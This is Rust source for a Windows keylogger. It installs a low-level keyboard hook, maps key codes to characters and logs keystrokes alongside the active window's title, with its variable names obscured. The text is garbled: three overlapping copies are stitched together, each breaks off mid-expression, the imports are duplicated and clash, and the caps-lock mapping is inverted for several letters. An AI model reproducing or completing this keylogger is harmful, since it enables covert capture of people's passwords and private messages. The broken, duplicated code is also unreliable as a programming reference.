static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn x4(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize  || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            let current_window = GetForegroundWindow();
            if current_window != x2 {
                x2 = current_window;

                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                log_to_file(&format!("\n\n[Window: {}]\n", title.trim_end_matches('\0')));
            }

            let key = match p.vkCode as i32 {
                0x41 => if caps { if x1 { "A" } else { "a" } } else { if x1 { "A" } else { "a" } },
                0x42 => if caps { if x1 { "B" } else { "b" } } else { if x1 { "B" } else { "b" } },
                0x43 => if caps { if x1 { "c" } else { "C" } } else { if x1 { "C" } else { "c" } },
                0x44 => if caps { if x1 { "d" } else { "D" } } else { if x1 { "D" } else { "d" } },
                0x45 => if caps { if x1 { "e" } else { "E" } } else { if x1 { "E" } else { "e" } },
                0x46 => if caps { if x1 { "f" } else { "F" } } else { if x1 { "F" } else { "f" } },
                0x47 => if caps { if x1 { "g" } else { "G" } } else { if x1 { "G" } else { "g" } },
                0x48 => if caps { if x1 { "h" } else { "H" } } else { if x1 { "H" } else { "h" } },
                0x49 => if caps { if x1 { "i" } else { "I" } } else { if x1 { "I" } else { "i" } },
                0x4A => if caps { if x1 { "j" } else { "J" } } else { if x1 { "J" } else { "j" } },
                0x4B => if caps { if x1 { "k" } else { "K" } } else { if x1 { "K" } else { "k" } },
                0x4C => if caps { if x1 { "l" } else { "L" } } else { if x1 { "L" } else { "l" } },
                0x4D => if caps { if x1 { "m" } else { "M" } } else { if x1 { "M" } else { "m" } },
                0x4E => if caps { if x1 { "n" } else { "N" } } else { if x1 { "N" } else { "n" } },
                0x4F => if caps { if x1 { "o" } else { "O" } } else { if x1 { "O" } else { "o" } },
                0x50 => if caps { if x1 { "p" } else { "P" } } else { if x1 { "P" } else { "p" } },
                0x51 => if caps { if x1 { "q" } else { "Q" } }
use std::ptr;
use winapi::shared::windef::HWND;
use winapi::shared::windef::HHOOK;
use winapi::um::winuser::{
    GetForegroundWindow, GetKeyState, GetWindowTextW, HC_ACTION, HHOOK, HWND, KBDLLHOOKSTRUCT,
    LPARAM, WM_KEYDOWN, WM_SYSKEYDOWN, VK_CAPITAL,
};

static mut x1: bool = false;
static mut x2: *mut HWND = ptr::null_mut();
static mut x3: HHOOK = ptr::null_mut();

unsafe extern "system" fn x4(n_code: i32, w_param: usize, l_param: LPARAM) -> i32 {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize  || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            let current_window = GetForegroundWindow();
            if current_window != x2 {
                x2 = current_window;

                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                log_to_file(&format!("\n\n[Window: {}]\n", title.trim_end_matches('\0')));
            }

            let key = match p.vkCode as i32 {
                0x41 => if caps { if x1 { "A" } else { "a" } } else { if x1 { "A" } else { "a" } },
                0x42 => if caps { if x1 { "B" } else { "b" } } else { if x1 { "B" } else { "b" } },
                0x43 => if caps { if x1 { "c" } else { "C" } } else { if x1 { "C" } else { "c" } },
                0x44 => if caps { if x1 { "d" } else { "D" } } else { if x1 { "D" } else { "d" } },
                0x45 => if caps { if x1 { "e" } else { "E" } } else { if x1 { "E" } else { "e" } },
                0x46 => if caps { if x1 { "f" } else { "F" } } else { if x1 { "F" } else { "f" } },
                0x47 => if caps { if x1 { "g" } else { "G" } } else { if x1 { "G" } else { "g" } },
                0x48 => if caps { if x1 { "h" } else { "H" } } else { if x1 { "H" } else { "h" } },
                0x49 => if caps { if x1 { "i" } else { "I" } } else { if x1 { "I" } else { "i" } },
                0x4A => if caps { if x1 { "j" } else { "J" } } else { if x1 { "J" } else { "j" } },
                0x4B => if caps { if x1 { "k" } else { "K" } } else { if x1 { "K" } else { "k" } },
                0x4C => if caps { if x1 { "l" } else { "L" } } else { if x1 { "L" } else { "l" } },
                0x4D => if caps { if x1 { "m" } else { "M" } } else { if x1 { "M" } else { "m" } },
                0x4E => if caps { if x1 { "n" } else { "N" } } else { if x1 { "N" } else { "n" } },
                0x4F => if caps { if x1 { "o" } else { "O" } } else { if x1 { "O" }
use std::ptr;
use winapi::shared::windef::HWND;
use winapi::shared::windef::HHOOK;
use winapi::um::winuser::{
    GetForegroundWindow, GetKeyState, GetWindowTextW, HC_ACTION, HHOOK, HWND, KBDLLHOOKSTRUCT,
    LPARAM, WM_KEYDOWN, WM_SYSKEYDOWN, VK_CAPITAL,
};

static mut x1: bool = false;
static mut x2: *mut HWND = ptr::null_mut();
static mut x3: HHOOK = ptr::null_mut();

unsafe extern "system" fn x4(n_code: i32, w_param: usize, l_param: LPARAM) -> i32 {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize  || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            let current_window = GetForegroundWindow();
            if current_window != x2 {
                x2 = current_window;

                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                log_to_file(&format!("\n\n[Window: {}]\n", title.trim_end_matches('\0')));
            }

            let key = match p.vkCode as i32 {
                0x41 => if caps { if x1 { "A" } else { "a" } } else { if x1 { "A" } else { "a" } },
                0x42 => if caps { if x1 { "B" } else { "b" } } else { if x1 { "B" } else { "b" } },
                0x43 => if caps { if x1 { "c" } else { "C" } } else { if x1 { "C" } else { "c" } },
                0x44 => if caps { if x1 { "d" } else { "D" } } else { if x1 { "D" } else { "d" } },
                0x45 => if caps { if x1 { "e" } else { "E" } } else { if x1 { "E" } else { "e" } },
                0x46 => if caps { if x1 { "f" } else { "F" } } else { if x1 { "F" } else { "f" } },
                0x47 => if caps { if x1 { "g" } else { "G" } } else { if x1 { "G" } else { "g" } },
                0x48 => if caps { if x1 { "h" } else { "H" } } else { if x1 { "H" } else { "h" } },
                0x49 => if caps { if x1 { "i" } else { "I" } } else { if x1 { "I" } else { "i" } },
                0x4A => if caps { if x1 { "j" } else { "J" } } else { if x1 { "J" } else { "j" } },
                0x4B => if caps { if x1 { "k" } else { "K" } } else { if x1 { "K" } else { "k" } },
                0x4C => if caps { if x1 { "l" } else { "L" } } else { if x1 { "L" } else { "l" } },
                0x4D => if caps { if x1 { "m" } else { "M" } } else { if x1 { "M" } else { "m" } },
                0x4E => if caps { if x1 { "n" } else { "N" } } else { if x1 { "N" } else { "n" } },
                0x4F => if caps { if x1 { "o" } else { "O" } } else { if x1 { "O" }
